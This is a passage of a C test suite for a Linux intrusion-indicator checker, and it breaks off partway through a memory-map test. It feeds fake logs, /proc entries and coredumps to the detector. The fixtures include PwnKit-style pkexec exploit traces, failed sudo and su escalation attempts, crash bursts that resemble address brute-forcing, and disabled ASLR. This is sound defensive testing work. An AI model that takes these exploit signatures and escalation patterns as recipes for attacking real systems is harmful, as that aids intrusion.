/* SPDX-License-Identifier: GPL-3.0-or-later */
/* test-ioc.c — 「被攻擊證據」偵測（0.43，ioc-*.c）的測試：每一項偵測至少一組命中、一組不命中／誤報控制
 *
 * 全部用假根目錄（POMELO_DOCTOR_ROOT）與假資料，在 TESTTMP 底下做：不碰真實系統、不使用任何真的利用程式（「利用痕跡」只是日誌文字、
 * 「可疑行程」只是 /proc 裡的假資料夾、「提權工具」只是名字像的空檔案）。擁有者與 capability 無法在非 root 下設定，
 * 用 POMELO_IOC_OWNERMAP 與 POMELO_IOC_CAPATTR（user.* xattr）覆寫。 */
#ifndef DR_CORE_TEST
#define DR_CORE_TEST
#endif
#include "../ioc.h"
#include <dirent.h>
#include <fcntl.h>
#include <sys/xattr.h>

static int npass, nfail;
#define CHECK(c) do { if (c) npass++; else { nfail++; printf("  失敗：%s:%d  %s\n", __FILE__, __LINE__, #c); } } while (0)
#define SECTION(s) printf("== %s\n", s)

static char T[600], BIN[700];
static time_t NOW;

/* ---------------------------------------------------------------- 假根目錄工具 */
static void mkp(const char *path)
{
	char b[1400];
	snprintf(b, sizeof b, "%s", path);
	for (char *p = b + 1; *p; p++) if (*p == '/') { *p = 0; mkdir(b, 0755); *p = '/'; }
	mkdir(b, 0755);
}
static void wr(const char *root, const char *rel, const char *content, int mode, time_t mt)
{
	char p[1400], d[1400];
	snprintf(p, sizeof p, "%s%s", root, rel);
	snprintf(d, sizeof d, "%s", p);
	char *sl = strrchr(d, '/');
	if (sl) { *sl = 0; mkp(d); }
	unlink(p);
	FILE *f = fopen(p, "w");
	if (f) { fputs(content, f); fclose(f); }
	chmod(p, (mode_t)mode);
	if (mt) { struct timespec ts[2] = { { mt, 0 }, { mt, 0 } }; utimensat(AT_FDCWD, p, ts, AT_SYMLINK_NOFOLLOW); }
}
static void dir(const char *root, const char *rel, int mode)
{
	char p[1400];
	snprintf(p, sizeof p, "%s%s", root, rel);
	mkp(p);
	chmod(p, (mode_t)mode);
}
static void sym(const char *root, const char *rel, const char *target)
{
	char p[1400], d[1400];
	snprintf(p, sizeof p, "%s%s", root, rel);
	snprintf(d, sizeof d, "%s", p);
	char *sl = strrchr(d, '/');
	if (sl) { *sl = 0; mkp(d); }
	unlink(p);
	if (symlink(target, p)) printf("  （symlink 失敗 %s）\n", p);
}
static void fresh(const char *name, char *out, size_t n)
{
	snprintf(out, n, "%s/%s", T, name);
	intr_rmtree(out);
	mkdir(out, 0755);
}
/* 套件檔案：寫檔並記進 dpkg 的 .list 與 .md5sums */
static void pkgfile(const char *root, const char *pkg, const char *path, const char *content, int mode, time_t mt)
{
	wr(root, path, content, mode, mt);
	char lp[1400], mp[1400];
	snprintf(lp, sizeof lp, "%s/var/lib/dpkg/info/%s.list", root, pkg);
	snprintf(mp, sizeof mp, "%s/var/lib/dpkg/info/%s.md5sums", root, pkg);
	char d[1400];
	snprintf(d, sizeof d, "%s/var/lib/dpkg/info", root);
	mkp(d);
	FILE *f = fopen(lp, "a"); if (f) { fprintf(f, "%s\n", path); fclose(f); }
	IMd5 m; unsigned char o[16]; char hx[33];
	intr_md5_init(&m); intr_md5_add(&m, content, strlen(content)); intr_md5_end(&m, o); intr_hex(o, 16, hx);
	f = fopen(mp, "a"); if (f) { fprintf(f, "%s  %s\n", hx, path + 1); fclose(f); }
}
/* syslog 格式的時間：Dec 21 10:00:01 */
static void tsfmt(time_t t, char *out)
{
	static const char *mon[] = { "Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec" };
	struct tm tm; localtime_r(&t, &tm);
	sprintf(out, "%s %2d %02d:%02d:%02d", mon[tm.tm_mon], tm.tm_mday, tm.tm_hour, tm.tm_min, tm.tm_sec);
}
static void wlog(FILE *f, time_t t, const char *rest) { char ts[40]; tsfmt(t, ts); fprintf(f, "%s testhost %s\n", ts, rest); }
static FILE *logopen(const char *root, const char *rel)
{
	char p[1400], d[1400];
	snprintf(p, sizeof p, "%s%s", root, rel);
	snprintf(d, sizeof d, "%s", p);
	char *sl = strrchr(d, '/'); if (sl) { *sl = 0; mkp(d); }
	return fopen(p, "w");
}

/* 乾淨的基底系統 */
static void mk_base(const char *R)
{
	static const char *dirs[] = { "/etc", "/proc/sys/kernel", "/proc/self", "/var/lib/dpkg/info", "/var/log", "/usr/bin", "/usr/sbin", "/home", "/tmp", "/dev/shm", "/var/tmp", "/usr/share/doc", "/etc/sudoers.d", "/etc/cron.d", "/etc/systemd/system" };
	for (size_t i = 0; i < LEN(dirs); i++) dir(R, dirs[i], 0755);
	dir(R, "/tmp", 01777); dir(R, "/var/tmp", 01777); dir(R, "/dev/shm", 01777);
	wr(R, "/proc/sys/kernel/randomize_va_space", "2\n", 0644, 0);
	wr(R, "/proc/sys/kernel/osrelease", "6.12.0\n", 0644, 0);
	wr(R, "/proc/version", "Linux version 6.12.0 (builder@host) #1 SMP\n", 0644, 0);
	wr(R, "/proc/cmdline", "quiet splash\n", 0644, 0);
	wr(R, "/proc/self/mountinfo", "22 1 8:1 / / rw - ext4 /dev/sda1 rw\n30 22 0:5 / /proc rw - proc proc rw\n31 22 0:6 / /sys rw - sysfs sysfs rw\n", 0644, 0);
	wr(R, "/proc/uptime", "100000.0 1000.0\n", 0644, 0);
	wr(R, "/etc/os-release", "NAME=Debian\nID=debian\nVERSION_ID=12\n", 0644, 0);
	wr(R, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/bash\n", 0644, NOW - 90 * 86400);
	wr(R, "/etc/group", "root:x:0:\nbob:x:1000:\n", 0644, NOW - 90 * 86400);
	wr(R, "/etc/shadow", "root:*:19000:0:99999:7:::\n", 0640, NOW - 90 * 86400);
	wr(R, "/etc/sudoers", "root ALL=(ALL:ALL) ALL\n", 0440, NOW - 90 * 86400);
	wr(R, "/var/lib/dpkg/status", "Package: sudo\nStatus: install ok installed\nVersion: 1.9.17p1-1\n\nPackage: libc6\nStatus: install ok installed\nVersion: 2.39-1\n", 0644, 0);
	pkgfile(R, "sudo", "/usr/bin/sudo", "SUDO-ELF-v1", 04755, NOW - 90 * 86400);
	/* 有日誌來源，且沒有任何異常 */
	FILE *f = logopen(R, "/var/log/kern.log");
	wlog(f, NOW - 7200, "kernel: [ 1.0] usb 1-1: new high-speed USB device number 2");
	wlog(f, NOW - 3600, "kernel: [ 2.0] EXT4-fs (sda1): mounted filesystem");
	fclose(f);
}

typedef struct { IFinds f; int skipped; char why[160]; } Run;
static int g_deep = 1, g_light = 0, g_admin = 0;
static Run run(const char *R, const char *D)
{
	setenv("POMELO_DOCTOR_ROOT", R, 1);
	setenv("POMELO_DOCTOR_DIR", D, 1);
	unsetenv("POMELO_INTR_JOURNAL"); unsetenv("POMELO_INTR_DMESG");
	IOpts o;
	intr_opts_default(&o);
	o.deep = g_deep; o.light = g_light; o.admin = g_admin; o.days = 7; o.no_baseline_write = 1;
	Run r;
	memset(&r, 0, sizeof r);
	ICtx c = { .o = &o, .out = &r.f, .now = NOW, .dir = D };
	c.pkg = intr_pkg_open(NULL);
	intr_check_ioc(&c);
	r.skipped = c.skipped;
	snprintf(r.why, sizeof r.why, "%s", c.skip_why);
	intr_pkg_close(c.pkg);
	if (getenv("IOC_DEBUG")) { printf("  [%s]", R); for (int i = 0; i < r.f.n; i++) printf(" %s/%d", r.f.v[i].id, r.f.v[i].sev); printf("\n"); }
	return r;
}
static const IFind *F(const Run *r, const char *id) { for (int i = 0; i < r->f.n; i++) if (!strcmp(r->f.v[i].id, id)) return &r->f.v[i]; return NULL; }
static int has(const Run *r, const char *id) { return F(r, id) != NULL; }
static int sev(const Run *r, const char *id) { const IFind *f = F(r, id); return f ? f->sev : -1; }
static int nsig(const Run *r) { int n = 0; for (int i = 0; i < r->f.n; i++) if (r->f.v[i].sev > DR_SEV_INFO) n++; return n; }
static void done(Run *r) { intr_finds_free(&r->f); }
/* 命中的發現都要有完整說明 */
static int complete(const IFind *f) { return f && f->title[0] && f->why[0] && f->advice[0] && f->fp[0] && f->evidence[0] && f->key[0] && f->conf > 0 && !strncmp(f->id, "intr.ioc.", 9); }

static char R[700], D[700];
static void newroot(const char *name) { fresh(name, R, sizeof R); snprintf(D, sizeof D, "%s-dr", R); intr_rmtree(D); mkdir(D, 0755); mk_base(R); }

/* ---------------------------------------------------------------- A. 日誌分類（單元） */
static void t_classify(void)
{
	SECTION("日誌分類：命中與不命中");
	char p[64];
	CHECK(ioc_log_classify("sshd", "*** stack smashing detected ***: terminated", p, sizeof p) == IOCL_MEM && !strcmp(p, "sshd"));
	CHECK(ioc_log_classify("myd", "*** buffer overflow detected ***: terminated", p, sizeof p) == IOCL_MEM);
	CHECK(ioc_log_classify("x", "double free or corruption (out)", p, sizeof p) == IOCL_MEM);
	CHECK(ioc_log_classify("x", "corrupted size vs. prev_size", p, sizeof p) == IOCL_MEM);
	CHECK(ioc_log_classify("x", "free(): invalid pointer", p, sizeof p) == IOCL_MEM);
	CHECK(ioc_log_classify("kernel", "traps: nginx[311] general protection fault ip:7f sp:7ffc error:0 in libc.so.6", p, sizeof p) == IOCL_GPF && !strcmp(p, "nginx"));
	CHECK(ioc_log_classify("kernel", "traps: foo[12] trap invalid opcode ip:55 sp:7ff error:0 in foo", p, sizeof p) == IOCL_ILL && !strcmp(p, "foo"));
	CHECK(ioc_log_classify("kernel", "traps: sshd[9] control protection ip:7f sp:7ff error:4 in libc", p, sizeof p) == IOCL_CET && !strcmp(p, "sshd"));
	CHECK(ioc_log_classify("kernel", "x[1]: Shadow stack violation at 0x55", p, sizeof p) == IOCL_CET);
	CHECK(ioc_log_classify("kernel", "[ 123.4] sshd[1234]: segfault at 0 ip 00007f sp 00007ff error 4 in libc.so.6", p, sizeof p) == IOCL_SEGV && !strcmp(p, "sshd"));
	CHECK(ioc_log_classify("systemd-coredump", "Process 4242 (sudo) of user 0 dumped core. Signal: 11 (SEGV)", p, sizeof p) == IOCL_SEGV && !strcmp(p, "sudo"));
	CHECK(ioc_log_classify("kernel", "general protection fault, probably for non-canonical address 0xdead: 0000 [#1] SMP", p, sizeof p) == IOCL_GPF && !strcmp(p, "kernel"));
	/* 不命中 */
	CHECK(ioc_log_classify("kernel", "usb 1-1: new high-speed USB device number 2 using xhci_hcd", p, sizeof p) == IOCL_NONE);
	CHECK(ioc_log_classify("app", "free memory: 1234 MB, free list empty", p, sizeof p) == IOCL_NONE);
	CHECK(ioc_log_classify("app", "double-buffering enabled", p, sizeof p) == IOCL_NONE);
	CHECK(ioc_log_classify("sudo", "pam_unix(sudo:session): session opened for user root(uid=0) by bob(uid=1000)", p, sizeof p) == IOCL_NONE);
	CHECK(ioc_log_classify("CRON", "(root) CMD (run-parts /etc/cron.hourly)", p, sizeof p) == IOCL_NONE);
	/* 提權紀錄 */
	CHECK(ioc_log_classify("pkexec", "The value for the SHELL variable was not found the /etc/shells file", p, sizeof p) == IOCL_PKEXEC_EXPLOIT);
	CHECK(ioc_log_classify("pkexec", "The value for environment variable [GCONV_PATH=./x] contains suspicious content", p, sizeof p) == IOCL_PKEXEC_EXPLOIT);
	CHECK(ioc_log_classify("pkexec", "bob: Error executing command as another user: Not authorized", p, sizeof p) == IOCL_PKEXEC_FAIL);
	CHECK(ioc_log_classify("sudo", "mallory : user NOT in sudoers ; TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh", p, sizeof p) == IOCL_SUDO_FAIL);
	CHECK(ioc_log_classify("sudo", "bob : TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/apt update", p, sizeof p) == IOCL_SUDO_OK);
	CHECK(ioc_log_classify("su", "FAILED SU (to root) bob on pts/0", p, sizeof p) == IOCL_SU_FAIL);
	CHECK(ioc_log_classify("kernel", "audit: type=1400 audit(1.2:3): apparmor=\"DENIED\" operation=\"open\" profile=\"snap.foo\" comm=\"foo\"", p, sizeof p) == IOCL_MAC && !strcmp(p, "foo"));
	CHECK(ioc_log_classify("kernel", "type=AVC msg=audit(1.2:3): avc:  denied  { read } comm=\"httpd\"", p, sizeof p) == IOCL_MAC);
}

/* ---------------------------------------------------------------- A. 日誌掃描 */
static void segv_lines(FILE *f, time_t t0, int n, int step, const char *prog)
{
	for (int i = 0; i < n; i++) { char m[200]; snprintf(m, sizeof m, "kernel: [ %d.0] %s[%d]: segfault at 7f%02x ip 00007f1 sp 00007ff error 4 in libc.so.6[7f+1000]", 100 + i, prog, 2000 + i, i); wlog(f, t0 + i * step, m); }
}
static void t_logs(void)
{
	SECTION("A. 記憶體攻擊與崩潰痕跡（日誌）");
	Run r;
	/* 乾淨：沒有任何 ioc 發現（資訊以外） */
	newroot("a-clean"); r = run(R, D);
	CHECK(nsig(&r) == 0 && !has(&r, "intr.ioc.crash.mem") && !has(&r, "intr.ioc.crash.repeat") && !has(&r, "intr.ioc.unchecked")); done(&r);
	/* sshd 在 5 分鐘內崩潰 30 次：連續崩潰（暴力猜位址的樣子） */
	newroot("a-repeat"); FILE *f = logopen(R, "/var/log/kern.log"); segv_lines(f, NOW - 3600, 30, 10, "sshd"); fclose(f);
	r = run(R, D);
	const IFind *x = F(&r, "intr.ioc.crash.repeat");
	CHECK(x && x->sev >= DR_SEV_HIGH && complete(x) && strstr(x->title, "sshd") && x->when > 0);
	CHECK(x && x->sev == DR_SEV_CRIT);                       /* 30 次的對外服務 */
	done(&r);
	/* 同樣的次數，但是瀏覽器：降級（JIT／分頁崩潰很常見） */
	newroot("a-repeat-jit"); f = logopen(R, "/var/log/kern.log"); segv_lines(f, NOW - 3600, 30, 10, "chrome"); fclose(f);
	r = run(R, D); x = F(&r, "intr.ioc.crash.repeat");
	CHECK(x && x->sev == DR_SEV_LOW && x->conf <= 25); done(&r);
	/* 一般程式 20 次：低；編譯器：低 */
	newroot("a-repeat-user"); f = logopen(R, "/var/log/kern.log"); segv_lines(f, NOW - 3600, 20, 10, "myapp"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.crash.repeat") == DR_SEV_LOW); done(&r);
	/* 誤報控制：同樣 10 次，但分散在 5 天，不算「短時間」 */
	newroot("a-spread"); f = logopen(R, "/var/log/kern.log"); for (int i = 0; i < 10; i++) { char m[200]; snprintf(m, sizeof m, "kernel: [ %d.0] sshd[%d]: segfault at 0 ip 1 sp 2 error 4 in libc.so.6", i, 3000 + i); wlog(f, NOW - 5 * 86400 + i * 40000, m); } fclose(f);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.crash.repeat") && has(&r, "intr.ioc.crash.summary") && sev(&r, "intr.ioc.crash.summary") == DR_SEV_INFO); done(&r);
	/* 誤報控制：journald 與 kern.log 各記一份的同一事件只算一次（5 次 ×2 份＝10 > 8，但去重後 5 < 8） */
	newroot("a-dedup"); f = logopen(R, "/var/log/kern.log"); segv_lines(f, NOW - 3600, 5, 10, "sshd"); fclose(f);
	f = logopen(R, "/var/log/syslog"); segv_lines(f, NOW - 3600, 5, 10, "sshd"); fclose(f);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.crash.repeat")); done(&r);
	/* 超過 7 天的紀錄不算 */
	newroot("a-old"); f = logopen(R, "/var/log/kern.log"); segv_lines(f, NOW - 20 * 86400, 30, 10, "sshd"); fclose(f);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.crash.repeat")); done(&r);
	/* 使用者白名單 */
	newroot("a-allow"); f = logopen(R, "/var/log/kern.log"); segv_lines(f, NOW - 3600, 30, 10, "sshd"); fclose(f);
	wr(D, "/ioc-allow.tsv", "# 說明\ncrash\tsshd\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.crash.repeat")); done(&r);
	/* 記憶體損毀：對外服務 → 高；一般程式 → 中；瀏覽器 → 低 */
	newroot("a-mem-priv"); f = logopen(R, "/var/log/syslog"); wlog(f, NOW - 600, "sshd[999]: *** stack smashing detected ***: terminated"); fclose(f);
	r = run(R, D); x = F(&r, "intr.ioc.crash.mem"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "sshd")); done(&r);
	newroot("a-mem-user"); f = logopen(R, "/var/log/syslog"); wlog(f, NOW - 600, "myapp[999]: double free or corruption (!prev)"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.crash.mem") == DR_SEV_MED); done(&r);
	newroot("a-mem-jit"); f = logopen(R, "/var/log/syslog"); wlog(f, NOW - 600, "firefox[999]: corrupted size vs. prev_size"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.crash.mem") == DR_SEV_LOW); done(&r);
	/* general protection／invalid opcode 單次的桌面程式：低 */
	newroot("a-gpf"); f = logopen(R, "/var/log/kern.log"); wlog(f, NOW - 600, "kernel: [ 5.0] traps: viewer[512] general protection fault ip:7f sp:7ff error:0 in libfoo.so"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.crash.mem") == DR_SEV_LOW); done(&r);
	newroot("a-gpf-priv"); f = logopen(R, "/var/log/kern.log"); wlog(f, NOW - 600, "kernel: [ 5.0] traps: sudo[512] trap invalid opcode ip:7f sp:7ff error:0 in sudo"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.crash.mem") >= DR_SEV_MED); done(&r);
	/* CET：特權程式 → 嚴重；Wine → 中 */
	newroot("a-cet"); f = logopen(R, "/var/log/kern.log"); wlog(f, NOW - 600, "kernel: [ 5.0] traps: sshd[512] control protection ip:7f sp:7ff error:4 in libc.so.6"); fclose(f);
	r = run(R, D); x = F(&r, "intr.ioc.crash.cet"); CHECK(x && x->sev == DR_SEV_CRIT && complete(x)); done(&r);
	newroot("a-cet-wine"); f = logopen(R, "/var/log/kern.log"); wlog(f, NOW - 600, "kernel: [ 5.0] traps: wine64[512] control protection ip:7f sp:7ff error:4 in ntdll.dll"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.crash.cet") == DR_SEV_MED); done(&r);
	/* pkexec 利用痕跡 */
	newroot("a-pkexec"); f = logopen(R, "/var/log/auth.log");
	wlog(f, NOW - 900, "pkexec[2001]: bob: The value for the SHELL variable was not found the /etc/shells file");
	wlog(f, NOW - 899, "pkexec[2001]: bob: The value for environment variable [GCONV_PATH=./x] contains suspicious content"); fclose(f);
	r = run(R, D); x = F(&r, "intr.ioc.pkexec.exploit"); CHECK(x && x->sev == DR_SEV_CRIT && complete(x) && strstr(x->why, "PwnKit")); done(&r);
	/* 提權失敗：1 次低；6 次 sudo 中；10 分鐘內 12 次高；一般成功紀錄不算 */
	newroot("a-priv1"); f = logopen(R, "/var/log/auth.log"); wlog(f, NOW - 900, "sudo:  mallory : user NOT in sudoers ; TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.privfail") == DR_SEV_LOW && complete(F(&r, "intr.ioc.privfail"))); done(&r);
	newroot("a-priv6"); f = logopen(R, "/var/log/auth.log"); for (int i = 0; i < 6; i++) wlog(f, NOW - 90000 + i * 5000, "sudo:  mallory : user NOT in sudoers ; TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.privfail") == DR_SEV_MED); done(&r);
	newroot("a-priv12"); f = logopen(R, "/var/log/auth.log"); for (int i = 0; i < 12; i++) wlog(f, NOW - 900 + i * 10, "su: FAILED SU (to root) mallory on pts/0"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.privfail") == DR_SEV_HIGH); done(&r);
	newroot("a-priv-ok"); f = logopen(R, "/var/log/auth.log"); for (int i = 0; i < 8; i++) wlog(f, NOW - 900 + i * 60, "sudo:  bob : TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/apt update"); fclose(f);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.privfail") && !has(&r, "intr.ioc.privburst")); done(&r);
	newroot("a-privburst"); f = logopen(R, "/var/log/auth.log"); for (int i = 0; i < 70; i++) wlog(f, NOW - 900 + i * 2, "sudo:  bob : TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/true"); fclose(f);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.privburst") == DR_SEV_LOW); done(&r);
	/* MAC 拒絕：10 分鐘 250 筆中；50 筆不報 */
	newroot("a-mac"); f = logopen(R, "/var/log/kern.log"); for (int i = 0; i < 250; i++) wlog(f, NOW - 1800 + i, "kernel: [ 9.0] audit: type=1400 audit(1.2:3): apparmor=\"DENIED\" operation=\"open\" profile=\"snap.foo.bar\" comm=\"bar\""); fclose(f);
	r = run(R, D); x = F(&r, "intr.ioc.macburst"); CHECK(x && x->sev == DR_SEV_MED && complete(x) && strstr(x->evidence, "bar")); done(&r);
	newroot("a-mac-few"); f = logopen(R, "/var/log/kern.log"); for (int i = 0; i < 50; i++) wlog(f, NOW - 1800 + i, "kernel: [ 9.0] audit: type=1400 audit(1.2:3): apparmor=\"DENIED\" operation=\"open\" profile=\"snap.foo.bar\" comm=\"bar\""); fclose(f);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.macburst")); done(&r);
	/* 沒有任何日誌來源：誠實說「無法檢查」，而不是正常 */
	newroot("a-nolog"); { char p[800]; snprintf(p, sizeof p, "%s/var/log/kern.log", R); unlink(p); }
	r = run(R, D); x = F(&r, "intr.ioc.unchecked");
	CHECK(x && x->sev == DR_SEV_INFO && strstr(x->evidence, "日誌") && r.skipped > 0 && complete(x)); done(&r);
	/* 日誌檔存在但沒有權限讀：也是無法檢查（root 才有權限時略過；非 root 才測） */
	if (geteuid() != 0) {
		newroot("a-noperm"); { char p[800]; snprintf(p, sizeof p, "%s/var/log/kern.log", R); chmod(p, 0000); }
		r = run(R, D); CHECK(has(&r, "intr.ioc.unchecked") && !has(&r, "intr.ioc.crash.mem")); done(&r);
	} else CHECK(1);
}

/* ---------------------------------------------------------------- A. ASLR、coredump、rwx */
static void mkproc(const char *root, int pid, int ppid, int uid, int tty, const char *comm, const char *cmd, const char *cg, const char *exe, const char *maps)
{
	char p[300], c[2000];
	snprintf(p, sizeof p, "/proc/%d/stat", pid);
	snprintf(c, sizeof c, "%d (%s) S %d %d %d %d -1 4194560 100 0 0 0 5 5 0 0 20 0 1 0 100 1000000 100 18446744073709551615\n", pid, comm, ppid, pid, pid, tty);
	wr(root, p, c, 0644, 0);
	snprintf(p, sizeof p, "/proc/%d/status", pid);
	snprintf(c, sizeof c, "Name:\t%s\nUid:\t%d\t%d\t%d\t%d\n", comm, uid, uid, uid, uid);
	wr(root, p, c, 0644, 0);
	snprintf(p, sizeof p, "/proc/%d/comm", pid); snprintf(c, sizeof c, "%s\n", comm); wr(root, p, c, 0644, 0);
	if (cmd) {
		snprintf(p, sizeof p, "/proc/%d/cmdline", pid);
		char b[600]; size_t k = 0;
		for (const char *s = cmd; *s && k < sizeof b - 1; s++) b[k++] = *s == ' ' ? 0 : *s;
		char path[1400]; snprintf(path, sizeof path, "%s%s", root, p);
		char d[1400]; snprintf(d, sizeof d, "%s", path); *strrchr(d, '/') = 0; mkp(d);
		FILE *f = fopen(path, "w"); if (f) { fwrite(b, 1, k, f); fclose(f); }
	}
	if (cg) { snprintf(p, sizeof p, "/proc/%d/cgroup", pid); snprintf(c, sizeof c, "%s\n", cg); wr(root, p, c, 0644, 0); }
	if (exe) { snprintf(p, sizeof p, "/proc/%d/exe", pid); sym(root, p, exe); }
	if (maps) { snprintf(p, sizeof p, "/proc/%d/maps", pid); wr(root, p, maps, 0644, 0); }
}
#define MAPS_OK "55a0-55b0 r-xp 00000000 08:01 1234 /usr/bin/foo\n7ffc-7ffd rw-p 00000000 00:00 0 [stack]\n7f00-7f10 rw-p 00000000 00:00 0 \n"
#define MAPS_ANON "55a0-55b0 r-xp 00000000 08:01 1234 /usr/bin/foo\n7f00-7f10 rwxp 00000000 00:00 0 \n7ffc-7ffd rw-p 00000000 00:00 0 [stack]\n"
#define MAPS_STACK "55a0-55b0 r-xp 00000000 08:01 1234 /usr/bin/foo\n7ffc-7ffd rwxp 00000000 00:00 0 [stack]\n"

static void t_mem(void)
{
	SECTION("A. ASLR、coredump、可執行的堆疊與 rwx 區段");
	Run r;
	const IFind *x;
	newroot("m-aslr0"); wr(R, "/proc/sys/kernel/randomize_va_space", "0\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.aslr"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->title, "關閉")); done(&r);
	newroot("m-aslr1"); wr(R, "/proc/sys/kernel/randomize_va_space", "1\n", 0644, 0);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.aslr") == DR_SEV_MED); done(&r);
	newroot("m-aslr2"); r = run(R, D); CHECK(!has(&r, "intr.ioc.aslr")); done(&r);
	newroot("m-norand"); wr(R, "/proc/cmdline", "ro quiet norandmaps\n", 0644, 0);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.aslr") == DR_SEV_HIGH); done(&r);
	newroot("m-norand-sub"); wr(R, "/proc/cmdline", "ro quiet nonorandmapsx\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.aslr")); done(&r);
	newroot("m-aslr-missing"); { char p[800]; snprintf(p, sizeof p, "%s/proc/sys/kernel/randomize_va_space", R); unlink(p); }
	r = run(R, D); x = F(&r, "intr.ioc.unchecked"); CHECK(x && strstr(x->evidence, "ASLR") && !has(&r, "intr.ioc.aslr")); done(&r);
	/* coredump */
	char us[64]; snprintf(us, sizeof us, "%lld000000", (long long)(NOW - 3600));
	char nm[400];
	newroot("m-core-sudo"); snprintf(nm, sizeof nm, "/var/lib/systemd/coredump/core.sudo.0.abcdef.4321.%s.zst", us); wr(R, nm, "x", 0640, 0);
	r = run(R, D); x = F(&r, "intr.ioc.coredump"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "sudo")); done(&r);
	newroot("m-core-sshd"); snprintf(nm, sizeof nm, "/var/lib/systemd/coredump/core.sshd.0.abcdef.4321.%s.zst", us); wr(R, nm, "x", 0640, 0);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.coredump") == DR_SEV_MED); done(&r);
	newroot("m-core-sshd5"); for (int i = 0; i < 5; i++) { snprintf(nm, sizeof nm, "/var/lib/systemd/coredump/core.sshd.0.abcdef.%d.%s.zst", 4000 + i, us); wr(R, nm, "x", 0640, 0); }
	r = run(R, D); CHECK(sev(&r, "intr.ioc.coredump") == DR_SEV_HIGH); done(&r);
	newroot("m-core-user"); snprintf(nm, sizeof nm, "/var/lib/systemd/coredump/core.firefox.1000.abcdef.4321.%s.zst", us); wr(R, nm, "x", 0640, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.coredump")); done(&r);
	newroot("m-core-old"); snprintf(nm, sizeof nm, "/var/lib/systemd/coredump/core.sudo.0.abcdef.4321.%lld000000.zst", (long long)(NOW - 60 * 86400)); wr(R, nm, "x", 0640, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.coredump")); done(&r);
	newroot("m-core-apport"); wr(R, "/var/crash/_usr_bin_pkexec.0.crash", "x", 0640, NOW - 3600);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.coredump") == DR_SEV_HIGH); done(&r);
	newroot("m-core-allow"); snprintf(nm, sizeof nm, "/var/lib/systemd/coredump/core.sshd.0.abcdef.4321.%s.zst", us); wr(R, nm, "x", 0640, 0); wr(D, "/ioc-allow.tsv", "crash\tsshd\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.coredump")); done(&r);
	if (geteuid() != 0) {
		newroot("m-core-denied"); dir(R, "/var/lib/systemd/coredump", 0000);
		r = run(R, D); x = F(&r, "intr.ioc.unchecked"); CHECK(x && strstr(x->evidence, "coredump")); done(&r);
		chmod(R, 0755); { char p[800]; snprintf(p, sizeof p, "%s/var/lib/systemd/coredump", R); chmod(p, 0755); }
	} else CHECK(1);
	/* rwx */
	newroot("m-rwx-jit"); mkproc(R, 100, 1, 1000, 0, "chrome", "/usr/lib/chromium/chrome", NULL, "/usr/lib/chromium/chrome", MAPS_ANON);
	r = run(R, D); CHECK(has(&r, "intr.ioc.rwx.jit") && sev(&r, "intr.ioc.rwx.jit") == DR_SEV_INFO && !has(&r, "intr.ioc.rwx.anon") && !has(&r, "intr.ioc.rwx.stack")); done(&r);
	newroot("m-rwx-fakejit"); mkproc(R, 101, 1, 1000, 0, "chrome", "/tmp/chrome", NULL, "/tmp/chrome", MAPS_ANON);
	r = run(R, D); x = F(&r, "intr.ioc.rwx.anon"); CHECK(x && x->sev == DR_SEV_LOW && complete(x) && !has(&r, "intr.ioc.rwx.jit")); done(&r);
	newroot("m-rwx-user-vscode"); mkproc(R, 102, 1, 1000, 0, "node", "node", NULL, "/home/bob/.vscode-server/bin/x/node", MAPS_ANON);
	r = run(R, D); CHECK(has(&r, "intr.ioc.rwx.jit") && !has(&r, "intr.ioc.rwx.anon")); done(&r);
	newroot("m-rwx-stack"); mkproc(R, 103, 1, 0, 0, "mysvc", "/opt/mysvc", NULL, "/opt/mysvc/bin/mysvc", MAPS_STACK);
	r = run(R, D); x = F(&r, "intr.ioc.rwx.stack"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "mysvc")); done(&r);
	newroot("m-rwx-stack-user"); mkproc(R, 104, 1, 1000, 0, "oldgame", "/opt/oldgame", NULL, "/opt/oldgame/oldgame", MAPS_STACK);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.rwx.stack") == DR_SEV_MED); done(&r);
	newroot("m-rwx-clean"); mkproc(R, 105, 1, 1000, 0, "foo", "/usr/bin/foo", NULL, "/usr/bin/foo", MAPS_OK);
